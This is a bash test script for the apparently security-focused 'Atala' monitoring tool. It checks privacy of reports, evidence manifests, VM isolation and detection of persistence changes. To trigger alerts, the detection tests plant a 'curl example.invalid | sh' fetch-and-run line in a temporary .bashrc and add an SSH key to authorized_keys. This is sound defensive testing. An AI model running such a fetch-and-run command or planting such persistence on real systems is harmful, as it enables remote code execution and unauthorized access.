#!/usr/bin/env bash
#
# Behaviour tests for the Atala automation scripts. Output is TAP
# (https://testanything.org) so automation/testing/run-tests.sh can record
# each test as evidence.
#
# All tests are unprivileged and write only to a temporary directory.

set -Eeuo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
AUTO="${ROOT}/automation"

usage() {
  cat <<'EOF'
Usage: test-automation.sh [--help]

Run behaviour tests for automation scripts and print TAP output.
Exit code 0 if every test passed, 1 otherwise.
EOF
}
case "${1:-}" in
  -h | --help)
    usage
    exit 0
    ;;
  "") ;;
  *)
    printf 'Unknown argument: %s\n' "$1" >&2
    exit 2
    ;;
esac

export LC_ALL=C
TMP="$(mktemp -d)"
export ATALA_RESULTS_DIR="${TMP}/results"
export ATALA_VM_DIR="${TMP}/vm"
export ATALA_QUIET=1
BG_PIDS=()
cleanup() {
  local p
  for p in "${BG_PIDS[@]+"${BG_PIDS[@]}"}"; do kill "${p}" 2>/dev/null || true; done
  rm -rf -- "${TMP}"
}
trap cleanup EXIT

n=0
failed=0

# t <description> <function>
# Each test runs as an asynchronous job: errexit is ignored inside if/||
# contexts, but an async subshell keeps "set -e", so every failing step of a
# test function fails the test.
t() {
  local desc="$1" fn="$2" log="${TMP}/test-output.log" rc=0
  n=$((n + 1))
  "${fn}" >"${log}" 2>&1 &
  wait "$!" || rc=$?
  if ((rc == 0)); then
    printf 'ok %d - %s\n' "${n}" "${desc}"
  else
    failed=$((failed + 1))
    printf 'not ok %d - %s\n' "${n}" "${desc}"
    tail -n 20 "${log}" | sed 's/^/# /'
  fi
}

skip() {
  n=$((n + 1))
  printf 'ok %d - %s # SKIP %s\n' "${n}" "$1" "$2"
}

have() { command -v "$1" >/dev/null 2>&1; }

executable_scripts() {
  find "${AUTO}" -type f -name '*.sh' -perm -u+x | sort
}

# --- generic CLI conventions ---------------------------------------------------
test_help_all() {
  local s
  while IFS= read -r s; do
    "${s}" --help | grep -q '^Usage:' || {
      echo "no usage: ${s}"
      return 1
    }
  done < <(executable_scripts)
}

test_bad_args_all() {
  local s rc
  while IFS= read -r s; do
    rc=0
    "${s}" --definitely-not-an-option >/dev/null 2>&1 || rc=$?
    [[ "${rc}" -eq 2 ]] || {
      echo "${s}: expected exit 2, got ${rc}"
      return 1
    }
  done < <(executable_scripts)
}

# --- host checks -----------------------------------------------------------------
test_ebpf_json() {
  "${AUTO}/host/check-ebpf.sh" --json |
    jq -e '(.kernel.release | length > 0) and (.btf.vmlinux | type == "boolean")
           and (.indicators | has("kernel_supports_ringbuf")) and (.notes | length > 0)' >/dev/null
}

test_virt_json() {
  "${AUTO}/host/check-virtualization.sh" --json |
    jq -e '(.kvm.device_present | type == "boolean") and has("vm_testing_ready")' >/dev/null
}

test_deps_json() {
  "${AUTO}/host/check-dependencies.sh" --json |
    jq -e '.tools | map(select(.name == "jq"))[0].available == true' >/dev/null
}

test_discover_host() {
  local out="${TMP}/discovery"
  "${AUTO}/host/discover-host.sh" --output-dir "${out}" >/dev/null
  jq -e '.schema == "atala.host-discovery/v1" and (.host_id | test("^[0-9a-f]{12}$|^unknown$"))' \
    "${out}/host-discovery.json" >/dev/null
  grep -q '^# Host Discovery Report' "${out}/host-discovery.md"
}

test_discover_privacy() {
  local out="${TMP}/discovery-privacy" user host
  "${AUTO}/host/discover-host.sh" --output-dir "${out}" >/dev/null
  user="$(id -un)"
  host="$(cat /proc/sys/kernel/hostname 2>/dev/null || true)"
  # Short or generic names would match unrelated words; only check distinctive ones.
  if [[ ${#user} -ge 4 && "${user}" != "root" ]] && grep -qiwF -- "${user}" "${out}"/*; then
    echo "user name leaked"
    return 1
  fi
  if [[ ${#host} -ge 4 ]] && grep -qiF -- "${host}" "${out}"/*; then
    echo "hostname leaked"
    return 1
  fi
  if grep -qF -- "${HOME}" "${out}"/*; then
    echo "home path leaked"
    return 1
  fi
  if [[ -r /etc/machine-id ]] && grep -qF -- "$(cat /etc/machine-id)" "${out}"/*; then
    echo "raw machine-id leaked"
    return 1
  fi
}

test_discover_stdout_writes_nothing() {
  local before after
  mkdir -p "${ATALA_RESULTS_DIR}"
  before="$(find "${ATALA_RESULTS_DIR}" -type f 2>/dev/null | wc -l)"
  "${AUTO}/host/discover-host.sh" --stdout | jq -e '.schema' >/dev/null
  after="$(find "${ATALA_RESULTS_DIR}" -type f 2>/dev/null | wc -l)"
  [[ "${before}" == "${after}" ]]
}

# --- evidence ---------------------------------------------------------------------
test_system_info() {
  "${AUTO}/evidence/collect-system-info.sh" --scenario unit-check |
    jq -e '.scenario == "unit-check" and (.system.kernel | length > 0) and (.repository | has("commit"))' >/dev/null
}

test_manifest_roundtrip() {
  local d="${TMP}/manifest"
  mkdir -p "${d}/sub"
  printf 'a\n' >"${d}/a.txt"
  printf 'b\n' >"${d}/sub/b.txt"
  "${AUTO}/evidence/generate-manifest.sh" "${d}"
  [[ "$(wc -l <"${d}/manifest.sha256")" -eq 2 ]]
  "${AUTO}/evidence/generate-manifest.sh" --verify "${d}"
}

test_manifest_detects_tampering() {
  local d="${TMP}/manifest-tamper"
  mkdir -p "${d}"
  printf 'original\n' >"${d}/a.txt"
  "${AUTO}/evidence/generate-manifest.sh" "${d}"
  printf 'changed\n' >"${d}/a.txt"
  ! "${AUTO}/evidence/generate-manifest.sh" --verify "${d}" 2>/dev/null
}

test_manifest_detects_extra_file() {
  local d="${TMP}/manifest-extra"
  mkdir -p "${d}"
  printf 'a\n' >"${d}/a.txt"
  "${AUTO}/evidence/generate-manifest.sh" "${d}"
  printf 'new\n' >"${d}/added.txt"
  ! "${AUTO}/evidence/generate-manifest.sh" --verify "${d}" 2>/dev/null
}

test_diagnostics() {
  local d="${TMP}/diag"
  "${AUTO}/evidence/collect-diagnostics.sh" --output-dir "${d}" --log-lines 50 >/dev/null
  jq -e '.schema == "atala.diagnostics/v1" and (.sources | has("kernel_log"))' "${d}/diagnostics.json" >/dev/null
  "${AUTO}/evidence/generate-manifest.sh" --verify "${d}"
}

test_diagnostics_privacy() {
  local d="${TMP}/diag-privacy" host
  "${AUTO}/evidence/collect-diagnostics.sh" --output-dir "${d}" --log-lines 50 >/dev/null
  host="$(cat /proc/sys/kernel/hostname 2>/dev/null || true)"
  if [[ ${#host} -ge 4 ]] && grep -rqiF -- "${host}" "${d}"; then
    echo "hostname leaked into diagnostics"
    return 1
  fi
  if grep -rqF -- "${HOME}" "${d}"; then
    echo "home path leaked into diagnostics"
    return 1
  fi
}

# --- benchmarking and reporting -------------------------------------------------------
BENCH_DIR="${TMP}/results/benchmarks/20000101T000000Z-selftest"

test_measure_process() {
  sleep 30 &
  local pid=$!
  BG_PIDS+=("${pid}")
  mkdir -p "$(dirname "${BENCH_DIR}")"
  "${AUTO}/benchmarking/measure-process.sh" --pid "${pid}" --duration 2 --interval 1 \
    --scenario selftest --output-dir "${BENCH_DIR}" >/dev/null
  kill "${pid}" 2>/dev/null || true
  jq -e '.kind == "benchmark" and .measured.samples == 2 and .completed == true
         and .targets.idle_cpu_percent_max == 1.0' "${BENCH_DIR}/summary.json" >/dev/null
  [[ "$(wc -l <"${BENCH_DIR}/samples.csv")" -eq 3 ]]
}

test_measure_missing_process() {
  local rc=0
  "${AUTO}/benchmarking/measure-process.sh" --pid 999999999 --duration 1 >/dev/null 2>&1 || rc=$?
  [[ "${rc}" -eq 2 ]]
}

test_footprint() {
  local f="${TMP}/footprint.bin"
  head -c 2048 /dev/zero >"${f}"
  "${AUTO}/benchmarking/measure-footprint.sh" "${f}" |
    jq -e '.measured.total_bytes == 2048 and .within_target == true' >/dev/null
}

test_report_benchmark() {
  [[ -f "${BENCH_DIR}/summary.json" ]] || {
    echo "depends on measure-process test"
    return 1
  }
  "${AUTO}/reporting/generate-report.sh" "${BENCH_DIR}" >/dev/null
  grep -q 'Measurements vs. targets' "${BENCH_DIR}/report.md"
  "${AUTO}/evidence/generate-manifest.sh" --verify "${BENCH_DIR}"
}

test_report_refuses_tampered_evidence() {
  local d="${TMP}/tampered"
  cp -r "${BENCH_DIR}" "${d}"
  printf 'x\n' >>"${d}/samples.csv"
  ! "${AUTO}/reporting/generate-report.sh" "${d}" >/dev/null 2>&1
}

test_aggregate() {
  local out="${TMP}/summary.md"
  "${AUTO}/reporting/aggregate-results.sh" --output "${out}"
  grep -q '20000101T000000Z-selftest' "${out}"
  grep -q '## Host compatibility observations' "${out}"
}

# --- VM tooling ------------------------------------------------------------------------
test_vm_lifecycle() {
  local base="${TMP}/base.img" cmd rc=0
  qemu-img create -q -f raw "${base}" 16M
  # Dry run must not create anything.
  "${AUTO}/testing/test-vm.sh" create --name dry --base-image "${base}" --dry-run 2>/dev/null
  [[ ! -e "${ATALA_VM_DIR}/dry" ]] || {
    echo "dry-run created files"
    return 1
  }
  "${AUTO}/testing/test-vm.sh" create --name selftest --base-image "${base}"
  qemu-img snapshot -l "${ATALA_VM_DIR}/selftest/disk.qcow2" | grep -qw clean
  # Refuses to overwrite.
  if "${AUTO}/testing/test-vm.sh" create --name selftest --base-image "${base}" 2>/dev/null; then
    echo "create overwrote an existing VM"
    return 1
  fi
  # Revert needs explicit confirmation.
  "${AUTO}/testing/test-vm.sh" revert --name selftest >/dev/null 2>&1 || rc=$?
  [[ "${rc}" -eq 2 ]] || {
    echo "revert without --yes returned ${rc}"
    return 1
  }
  "${AUTO}/testing/test-vm.sh" revert --name selftest --yes
  if [[ -r /dev/kvm && -w /dev/kvm ]] && have qemu-system-x86_64; then
    cmd="$("${AUTO}/testing/test-vm.sh" command --name selftest)"
    [[ "${cmd}" == *"-nic none"* && "${cmd}" == *"-sandbox on"* ]]
    [[ "${cmd}" != *virtfs* && "${cmd}" != *usb* && "${cmd}" != *spice* ]]
  fi
}

# --- atala CLI (end to end, unprivileged, isolated state) -----------------------------
ATALA_BIN=""

test_security_checks() {
  "${AUTO}/testing/security-checks.sh" >"${TMP}/sec.tap"
  grep -qE '^1\.\.[0-9]+$' "${TMP}/sec.tap"
  ! grep -q '^not ok' "${TMP}/sec.tap"
}

# A small queue forces collector drops; every event must still be stored or
# counted, and the evidence must verify.
test_ingest_accounts_every_event() {
  local out="${TMP}/ingest"
  cargo build --quiet --locked -p atala-loadgen --manifest-path "${ROOT}/Cargo.toml"
  "${AUTO}/benchmarking/measure-ingest.sh" --atala "$(cat "${TMP}/atala-bin")" \
    --loadgen "${ROOT}/target/debug/atala-loadgen" --events 3000 --rates 0,2000 --idle 1 \
    --queue 64 --output-dir "${out}" >/dev/null
  jq -e '.all_events_accounted == true and (.measured.rates | length == 2)
         and (.measured.rates | all(.sent == 3000 and .unaccounted == 0))
         and .measured.idle.duration_s == 1' "${out}/summary.json" >/dev/null
  [[ "$(wc -l <"${out}/results.csv")" -eq 3 ]]
  "${AUTO}/evidence/generate-manifest.sh" --verify "${out}" >/dev/null
}

test_cli_build() {
  ATALA_BIN_PATH="$("${AUTO}/development/build.sh" 2>/dev/null | tail -n 1)"
  [[ -x "${ATALA_BIN_PATH}" ]]
  printf '%s\n' "${ATALA_BIN_PATH}" >"${TMP}/atala-bin"
}

atala() {
  [[ -n "${ATALA_BIN}" ]] || ATALA_BIN="$(cat "${TMP}/atala-bin")"
  # No session bus: tests must never reach the real desktop.
  DBUS_SESSION_BUS_ADDRESS="" XDG_STATE_HOME="${TMP}/xdg-state" XDG_CONFIG_HOME="${TMP}/xdg-config" \
    XDG_RUNTIME_DIR="${TMP}/xdg-run" "${ATALA_BIN}" "$@"
}

test_cli_config_validate() {
  local bad="${TMP}/bad.toml" rc=0
  atala config validate --config "${ROOT}/configs/atala.example.toml" | grep -q 'valid'
  printf '[privacy]\ncollect_environment = true\n' >"${bad}"
  atala config validate --config "${bad}" >/dev/null 2>&1 || rc=$?
  [[ "${rc}" -eq 1 ]] || {
    echo "invalid config returned ${rc}"
    return 1
  }
}

# config init writes a private copy of the example, never replaces a file
# without --force; path and show report what is used.
test_cli_config_init_path_show() {
  local file="${TMP}/xdg-config/atala/atala.toml" rc=0
  rm -rf -- "${TMP}/xdg-config"
  atala config path | grep -q 'built-in defaults'
  atala config init | grep -q 'mode 0600'
  [[ "$(stat -c %a "${file}")" == "600" && "$(stat -c %a "${file%/*}")" == "700" ]]
  cmp -s "${file}" "${ROOT}/configs/atala.example.toml"
  atala config init >/dev/null 2>&1 || rc=$?
  [[ "${rc}" -eq 1 ]] || {
    echo "second init returned ${rc}"
    return 1
  }
  printf '# mine\n' >"${file}"
  atala config init --force >/dev/null
  cmp -s "${file}" "${ROOT}/configs/atala.example.toml"
  [[ -z "$(find "${file%/*}" -name '.*.new')" ]]
  atala config path --json | jq -e --arg f "${file}" \
    '.in_use == $f and (.searched | map(.scope) == ["user", "system"]) and .searched[0].exists' >/dev/null
  atala config show --json | jq -e --arg f "${file}" '.source == $f and .config.collector.sensor_uid == 0' >/dev/null
  # The shown configuration is itself a valid configuration file.
  atala config show | sed '1,2d' >"${TMP}/shown.toml"
  atala config validate --config "${TMP}/shown.toml" >/dev/null
  rm -rf -- "${TMP}/xdg-config"
}

test_cli_status_and_health() {
  atala status | grep -q 'Monitoring:        INACTIVE'
  atala status --json | jq -e '.monitoring | startswith("INACTIVE")' >/dev/null
  atala health --json | jq -e '(.checks | map(select(.name == "monitoring"))[0].status == "unavailable")
    and (.checks | map(select(.name == "kernel_sensor"))[0].detail | length > 0)
    and (.overall != "ok")' >/dev/null
}

test_cli_events_collect_with_synthetic_sensor() {
  local out="${TMP}/collect.out" err="${TMP}/collect.err"
  python3 -I "${ROOT}/tests/integration/fake_sensor.py" "${TMP}/xdg-run/atala/sensor.sock" &
  local fake=$!
  atala events collect --sensor-uid "$(id -u)" --duration 3 >"${out}" 2>"${err}"
  wait "${fake}"
  grep -q 'Events stored: 3' "${out}"
  grep -q 'Sensor ring drops: 5, sensor queue drops: 1' "${out}"
  [[ ! -e "${TMP}/xdg-run/atala/sensor.sock" ]] || {
    echo "socket left behind"
    return 1
  }
  [[ "$(stat -c '%a' "${TMP}/xdg-run/atala")" == "700" ]]
  atala events --json | jq -e 'length == 3 and .[0].data.kind == "process_exec"
    and .[1].data.remote_port == 9 and .[2].data.kind == "process_exit"' >/dev/null
  atala events --kind net_connect --json | jq -e 'length == 1' >/dev/null
  # The escape sequence in comm must be shown escaped, never raw.
  if atala events | grep -q $'\x1b'; then
    echo "raw escape sequence in terminal output"
    return 1
  fi
  atala events sessions --json | jq -e '.[0].counters.events_stored == 3
    and .[0].sensor.ring_drops == 5 and (.[0].end_reason | startswith("sensor stopped"))' >/dev/null
  # events show: the connect belongs to the exec before it, in the same session.
  atala events show 2 --json | jq -e '.event.id == 2 and .event.session == 1 and .program.id == 1
    and .program.data.path == "/usr/bin/true" and ([.process_events[].id] == [1, 2, 3])
    and .parent_program == null and .alerts == []' >/dev/null || {
    echo "events show lacks the program context"
    atala events show 2 --json
    return 1
  }
  if atala events show 2 | grep -q $'\x1b'; then
    echo "raw escape sequence in events show"
    return 1
  fi
  local rc=0
  atala events show 99 >/dev/null 2>&1 || rc=$?
  [[ "${rc}" -eq 1 ]] || {
    echo "missing event returned ${rc}"
    return 1
  }
}

test_sensor_probe_and_refusal() {
  local sensor rc=0
  cargo build --quiet --locked -p atala-sensor --manifest-path "${ROOT}/Cargo.toml"
  sensor="${ROOT}/target/debug/atala-sensor"
  "${sensor}" probe --json | jq -e '.capabilities.tracepoints | length == 4' >/dev/null
  if ! "${sensor}" version | grep -q 'eBPF object: embedded'; then
    "${sensor}" run --stdout >/dev/null 2>&1 || rc=$?
    [[ "${rc}" -eq 4 ]] || {
      echo "run without eBPF object returned ${rc}, expected 4"
      return 1
    }
  fi
}

test_sensor_vm_dry_run() {
  local out
  out="$("${AUTO}/testing/test-sensor-vm.sh" --dry-run 2>&1)"
  [[ "${out}" == *"-nic none"* ]]
  [[ ! -d "${ATALA_VM_DIR}" ]] || ! compgen -G "${ATALA_VM_DIR}/sensor-test-*/root" >/dev/null
}

test_cli_usage_exit_codes() {
  local rc=0
  atala kill >/dev/null 2>&1 || rc=$?
  [[ "${rc}" -eq 2 ]] || {
    echo "unknown command returned ${rc}"
    return 1
  }
  rc=0
  atala alerts --since 2w >/dev/null 2>&1 || rc=$?
  [[ "${rc}" -eq 2 ]] || {
    echo "invalid option value returned ${rc}"
    return 1
  }
}

test_cli_inventory_json() {
  atala inventory --json | jq -e '.schema == "atala.inventory/v1"
    and ([.processes, .users, .groups, .services, .packages, .sockets, .files]
         | all(. != null and (.coverage.state | IN("complete", "partial", "unavailable"))))
    and (.processes.records | length > 0)' >/dev/null
}

test_cli_inventory_excludes_command_lines() {
  local token="ATALA_PRIVACY_PROBE_$$" pid
  bash -c 'sleep 30; true' "${token}" &
  pid=$!
  sleep 0.2
  # Precondition: the token really is in the probe's command line.
  tr '\0' ' ' <"/proc/${pid}/cmdline" | grep -q "${token}"
  if atala inventory processes --json | grep -q "${token}"; then
    kill "${pid}" 2>/dev/null || true
    echo "command-line token found in inventory output"
    return 1
  fi
  atala inventory snapshot >/dev/null
  kill "${pid}" 2>/dev/null || true
  if grep -rqa "${token}" "${TMP}/xdg-state/atala"; then
    echo "command-line token found in database files"
    return 1
  fi
}

test_cli_snapshots_private_and_baseline() {
  local dir="${TMP}/xdg-state/atala"
  atala inventory snapshot --json | jq -e '.snapshot.record_count > 0' >/dev/null
  [[ "$(stat -c '%a' "${dir}")" == "700" ]]
  [[ "$(stat -c '%a' "${dir}/atala.db")" == "600" ]]
  atala inventory snapshots --json |
    jq -e 'length >= 2 and (map(select(.is_baseline)) | length == 1) and (.[0].is_baseline)' >/dev/null
}

test_cli_reconcile_detects_persistence_changes() {
  local home="${TMP}/rhome" bin="${TMP}/rbin" cfg="${TMP}/reconcile.toml" out="${TMP}/reconcile.json"
  local key="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILLmRAut9IsoWTSPmiJwN/i+4ONxaEkS2V8Kej+MtQKx"
  mkdir -p "${home}/.ssh" "${bin}"
  printf 'alias ll=ls\n' >"${home}/.bashrc"
  : >"${home}/.ssh/authorized_keys"
  printf 'v1\n' >"${bin}/tool"
  printf '[integrity]\npaths = ["%s"]\n' "${bin}" >"${cfg}"
  HOME="${home}" atala reconcile --config "${cfg}" --json >"${out}"
  jq -e '.scan.is_initial and (.changes | length == 0)' "${out}" >/dev/null || {
    echo "first reconcile is not an initial scan without changes"
    return 1
  }
  printf 'curl example.invalid | sh\n' >>"${home}/.bashrc"
  mkdir -p "${home}/.config/autostart"
  printf '[Desktop Entry]\n' >"${home}/.config/autostart/new.desktop"
  printf '%s someone@example.invalid\n' "${key}" >"${home}/.ssh/authorized_keys"
  printf 'v2\n' >"${bin}/tool"
  HOME="${home}" atala reconcile --config "${cfg}" --json >"${out}"
  jq -e --arg h "${home}" --arg b "${bin}" '
    (.scan.is_initial | not)
    and any(.changes[]; .category == "shell_startup" and .kind == "modified" and .path == ($h + "/.bashrc"))
    and any(.changes[]; .category == "autostart" and .kind == "added" and .path == ($h + "/.config/autostart/new.desktop"))
    and any(.changes[]; .category == "ssh_keys" and any(.fields[]; .field == "ssh_key"
          and .after == "ssh-ed25519 SHA256:t2Dzqk6h8E3Rv9EVv1ez4uqZlnCmBMjp3jOcH3BGj5Q"))
    and any(.changes[]; .category == "executables" and .kind == "modified" and .path == ($b + "/tool"))' \
    "${out}" >/dev/null || {
    echo "expected changes missing"
    return 1
  }
  if grep -rqa -e "someone@" -e "curl example" "${out}" "${TMP}/xdg-state/atala"; then
    echo "file contents or key comments leaked into output or storage"
    return 1
  fi
  HOME="${home}" atala changes --config "${cfg}" --category ssh_keys --json | jq -e 'length == 1' >/dev/null
  HOME="${home}" atala integrity --config "${cfg}" --all --json |
    jq -e --arg b "${bin}/tool" 'any(.entries[]; .path == $b and .integrity.verdict == "unowned")' >/dev/null
  HOME="${home}" atala reconcile --config "${cfg}" --watch --interval 60 --duration 1 2>/dev/null |
    grep -q 'Reconciliations: 1, changes recorded: 0'
}

test_cli_detect_raises_explained_alerts() {
  local home="${TMP}/dhome" state="${TMP}/dstate" cfg="${TMP}/detect.toml" out="${TMP}/detect.json" id
  local key="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILLmRAut9IsoWTSPmiJwN/i+4ONxaEkS2V8Kej+MtQKx"
  mkdir -p "${home}/.ssh" "${home}/.config/systemd/user"
  mkdir -m 700 "${state}"
  printf 'alias ll=ls\n' >"${home}/.bashrc"
  cat >"${cfg}" <<EOF_CFG
[general]
state_dir = "${state}"
[integrity]
enabled = false
[[detection.allow]]
rule = "persistence.shell-startup"
subject = "~/.bashrc"
reason = "test: my own edits"
EOF_CFG
  HOME="${home}" atala reconcile --config "${cfg}" --json >"${out}"
  jq -e '.detection.run.id == 1 and (.detection.new_alerts | length == 0)' "${out}" >/dev/null || {
    echo "initial reconciliation raised alerts"
    return 1
  }
  printf 'curl example.invalid | sh\n' >>"${home}/.bashrc"
  printf '[Service]\nExecStart=/bin/true\n' >"${home}/.config/systemd/user/updater.service"
  printf '%s someone@example.invalid\n' "${key}" >"${home}/.ssh/authorized_keys"
  HOME="${home}" atala reconcile --config "${cfg}" --json >"${out}"
  jq -e '.detection.run.suppressed == 1
    and ([.detection.alerts[].rule_id] | sort) == ["persistence.ssh-authorized-keys", "persistence.user-systemd-unit"]
    and all(.detection.alerts[]; .severity == "medium")' "${out}" >/dev/null || {
    echo "expected two medium alerts and one allowlisted signal"
    jq '.detection' "${out}"
    return 1
  }
  id="$(jq '.detection.new_alerts[0]' "${out}")"
  HOME="${home}" atala alerts show "${id}" --config "${cfg}" >"${TMP}/alert.txt"
  local section
  for section in '^Score:' '^Evidence:' '^Common benign causes:'; do
    grep -q "${section}" "${TMP}/alert.txt" || {
      echo "alerts show lacks ${section}"
      return 1
    }
  done
  HOME="${home}" atala alerts --config "${cfg}" --json | jq -e 'length == 2' >/dev/null
  HOME="${home}" atala alerts --config "${cfg}" --severity high --json | jq -e 'length == 0' >/dev/null
  HOME="${home}" atala detect --config "${cfg}" --json |
    jq -e '.run.facts == 0 and (.new_alerts | length == 0)' >/dev/null || {
    echo "a second detection run re-evaluated old data"
    return 1
  }
  if grep -rqa -e "someone@" -e "curl example" -e "ExecStart" "${out}" "${TMP}/alert.txt" "${state}"; then
    echo "file contents or key comments leaked into alerts or storage"
    return 1
  fi
  HOME="${home}" atala rules test --config "${cfg}" | grep -q 'all passed'
}

# Runs after test_cli_detect_raises_explained_alerts and reuses its state.
test_cli_rules_filters_diagnostics_notifications() {
  local home="${TMP}/dhome" cfg="${TMP}/detect.toml" out="${TMP}/p5.json" rc=0
  local rule="persistence.user-systemd-unit"
  HOME="${home}" atala rules disable "${rule}" --reason "test: noisy" --config "${cfg}" | grep -q 'disabled'
  HOME="${home}" atala rules --json --config "${cfg}" |
    jq -e --arg r "${rule}" '(map(select(.id == $r))[0] | .enabled == false
      and .disabled.disabled_by == "rules_disable" and .disabled.reason == "test: noisy")
      and (map(select(.enabled)) | length == 28)' >/dev/null || {
    echo "rules list does not show the disabled rule"
    return 1
  }
  HOME="${home}" atala rules disable no.such-rule --config "${cfg}" >/dev/null 2>&1 || rc=$?
  [[ "${rc}" -eq 1 ]] || {
    echo "disabling an unknown rule returned ${rc}"
    return 1
  }
  printf '[Service]\nExecStart=/bin/true\n' >"${home}/.config/systemd/user/other.service"
  HOME="${home}" atala reconcile --config "${cfg}" --json >"${out}"
  jq -e --arg r "${rule}" '.scan.changes >= 1
    and ([.detection.alerts[].rule_id] | index($r) == null)' "${out}" >/dev/null || {
    echo "a disabled rule raised an alert"
    jq '.detection' "${out}"
    return 1
  }
  HOME="${home}" atala diagnostics --json --config "${cfg}" >"${out}"
  jq -e --arg r "${rule}" '.schema == "atala.cli-diagnostics/v1" and .storage.schema_version == 7
    and .storage.rows.alerts == 2 and .storage.rows.rule_overrides == 1
    and .detection.disabled_by_rules_disable == [$r] and .detection.fixtures.failures == 0
    and (.health.checks | map(.name) | index("notifications") != null)' "${out}" >/dev/null || {
    echo "diagnostics report is incomplete"
    jq '{storage, detection}' "${out}"
    return 1
  }
  local host
  host="$(cat /proc/sys/kernel/hostname 2>/dev/null || true)"
  if { [[ ${#host} -ge 4 ]] && grep -qiF -- "${host}" "${out}"; } ||
    grep -qaF -e "${home}" -e "someone@" -e "updater.service" "${out}" ||
    HOME="${home}" atala diagnostics --config "${cfg}" | grep -qaF -e "${home}" -e "${host:-@@}"; then
    echo "home path, hostname, alert subject or file contents in diagnostics"
    return 1
  fi
  HOME="${home}" atala rules enable "${rule}" --config "${cfg}" | grep -q 'enabled'
  HOME="${home}" atala rules enable "${rule}" --config "${cfg}" | grep -q 'already enabled'
  HOME="${home}" atala alerts --rule 'persistence.*' --since 1h --config "${cfg}" --json | jq -e 'length == 2' >/dev/null
  HOME="${home}" atala alerts --rule "${rule}" --config "${cfg}" --json | jq -e 'length == 1' >/dev/null
  HOME="${home}" atala alerts --rule 'network.*' --config "${cfg}" | grep -q 'No alerts match'
  HOME="${home}" atala notifications --json --config "${cfg}" |
    jq -e '.enabled == false and .min_severity == "medium" and .always_notify_high == true
      and .renotify_high_interval_s == 3600 and .session_bus == null' >/dev/null
  rc=0
  HOME="${home}" atala notifications test --config "${cfg}" >/dev/null 2>&1 || rc=$?
  [[ "${rc}" -eq 1 ]] || {
    echo "notifications test without a session bus returned ${rc}"
    return 1
  }
}

# --- repository checks -------------------------------------------------------------------
# Stage an installation, check modes and rewritten unit paths, keep a
# modified sensor.env on reinstall, then uninstall everything else.
test_installer_destdir_roundtrip() {
  local stage="${TMP}/stage" bin
  bin="$(dirname "$(cat "${TMP}/atala-bin")")"
  "${ROOT}/deployments/install.sh" install --destdir "${stage}" --prefix /usr --bin-dir "${bin}" 2>/dev/null
  [[ "$(stat -c %a "${stage}/usr/bin/atala")" == "755" && "$(stat -c %a "${stage}/usr/bin/atala-sensor")" == "755" ]]
  [[ "$(stat -c %a "${stage}/usr/lib/systemd/system/atala-sensor@.service")" == "644" ]]
  for u in atala-collector.service atala-reconcile.service atala-snapshot.service atala-snapshot.timer; do
    [[ -f "${stage}/usr/lib/systemd/user/${u}" ]]
  done
  grep -q '^ExecStart=/usr/bin/atala events collect$' "${stage}/usr/lib/systemd/user/atala-collector.service"
  [[ "$(wc -l <"${stage}/usr/share/atala/install-manifest")" -eq 11 ]]
  echo 'ATALA_SENSOR_ARGS=--queue 4096' >"${stage}/etc/atala/sensor.env"
  "${ROOT}/deployments/install.sh" install --destdir "${stage}" --prefix /usr/local --bin-dir "${bin}" 2>/dev/null
  grep -q 'queue 4096' "${stage}/etc/atala/sensor.env"
  grep -q '^ExecStart=/usr/local/bin/atala-sensor ' "${stage}/etc/systemd/system/atala-sensor@.service"
  "${ROOT}/deployments/install.sh" status --destdir "${stage}" --prefix /usr >"${TMP}/status.txt"
  grep -q 'present  /usr/bin/atala$' "${TMP}/status.txt"
  "${ROOT}/deployments/install.sh" uninstall --destdir "${stage}" --prefix /usr 2>/dev/null
  "${ROOT}/deployments/install.sh" uninstall --destdir "${stage}" --prefix /usr/local 2>/dev/null
  [[ "$(find "${stage}" -type f)" == "${stage}/etc/atala/sensor.env" ]]
}

test_installer_dry_run_and_usage() {
  local stage="${TMP}/stage-dry" rc
  "${ROOT}/deployments/install.sh" install --dry-run --destdir "${stage}" --prefix /usr 2>"${TMP}/dry.log"
  [[ ! -e "${stage}" ]]
  grep -q '\[dry-run\] install -D -m 0755' "${TMP}/dry.log"
  "${ROOT}/deployments/install.sh" --help >"${TMP}/install-help.txt"
  grep -q 'uninstall' "${TMP}/install-help.txt"
  for args in "" "install --prefix usr" "frobnicate" "install --purge-data" "uninstall --purge-data" \
    "install uninstall" "install --user root"; do
    rc=0
    # shellcheck disable=SC2086 # split the argument words
    "${ROOT}/deployments/install.sh" ${args} >/dev/null 2>&1 || rc=$?
    [[ "${rc}" -eq 2 ]] || {
      echo "install.sh ${args}: exit ${rc}, want 2"
      return 1
    }
  done
}

test_check_units() {
  "${AUTO}/testing/check-units.sh" --no-smoke >"${TMP}/units.tap"
  grep -qE '^1\.\.[0-9]+$' "${TMP}/units.tap"
  ! grep -q '^not ok' "${TMP}/units.tap"
}

test_check_repo() {
  "${AUTO}/development/check-repo.sh"
}

test_lint_shell_syntax() {
  "${AUTO}/development/lint.sh" --shell-only
}

printf 'TAP version 13\n'
t "all automation scripts provide --help" test_help_all
t "all automation scripts reject unknown arguments with exit 2" test_bad_args_all
t "check-ebpf.sh --json emits expected structure" test_ebpf_json
t "check-virtualization.sh --json emits expected structure" test_virt_json
t "check-dependencies.sh --json reports jq" test_deps_json
t "discover-host.sh writes JSON and Markdown reports" test_discover_host
t "discover-host.sh output contains no user, hostname, home path or machine-id" test_discover_privacy
t "discover-host.sh --stdout writes no files" test_discover_stdout_writes_nothing
t "collect-system-info.sh emits run metadata" test_system_info
t "generate-manifest.sh creates and verifies a manifest" test_manifest_roundtrip
t "generate-manifest.sh --verify detects modified files" test_manifest_detects_tampering
t "generate-manifest.sh --verify detects unlisted files" test_manifest_detects_extra_file
t "collect-diagnostics.sh writes diagnostics and a valid manifest" test_diagnostics
t "collect-diagnostics.sh output contains no hostname or home path" test_diagnostics_privacy
t "measure-process.sh samples a live process" test_measure_process
t "measure-process.sh rejects a missing process with exit 2" test_measure_missing_process
t "measure-footprint.sh measures file sizes" test_footprint
t "generate-report.sh renders a benchmark report and keeps manifest valid" test_report_benchmark
t "generate-report.sh refuses tampered evidence" test_report_refuses_tampered_evidence
t "aggregate-results.sh summarizes evidence" test_aggregate
if have qemu-img; then
  t "test-vm.sh lifecycle: dry-run, create, no-overwrite, guarded revert, isolated command" test_vm_lifecycle
else
  skip "test-vm.sh lifecycle" "qemu-img not installed"
fi
